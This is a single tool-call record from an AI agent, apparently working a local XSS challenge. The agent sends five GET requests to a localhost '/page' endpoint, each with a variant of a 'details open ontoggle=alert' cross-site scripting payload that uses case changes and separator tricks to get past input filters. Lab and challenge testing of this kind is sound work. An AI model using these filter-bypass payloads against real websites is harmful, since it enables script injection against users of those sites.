# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 探测details标签解析边界寻找可执行payload","directly_call_identifier":"probe_details_500_variants","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32787","concurrent":5,"delay-seconds":0,"keyword":"XSS","max-body-size":4096,"method":"GET","paths":"/page?name=\u003cdetails open ontoggle=alert('XSS')\u003e\n/page?name=\u003cDETAILS OPEN ONTOGGLE=alert('XSS')\u003e\n/page?name=\u003cdetails/open/ontoggle=alert(1)\u003e\n/page?name=\u003cdetails ontoggle=open=alert('XSS')\u003e\n/page?name=\u003cdetails%0aopen%0aontoggle=alert('XSS')\u003e","redirect-times":3,"timeout":10}}
```

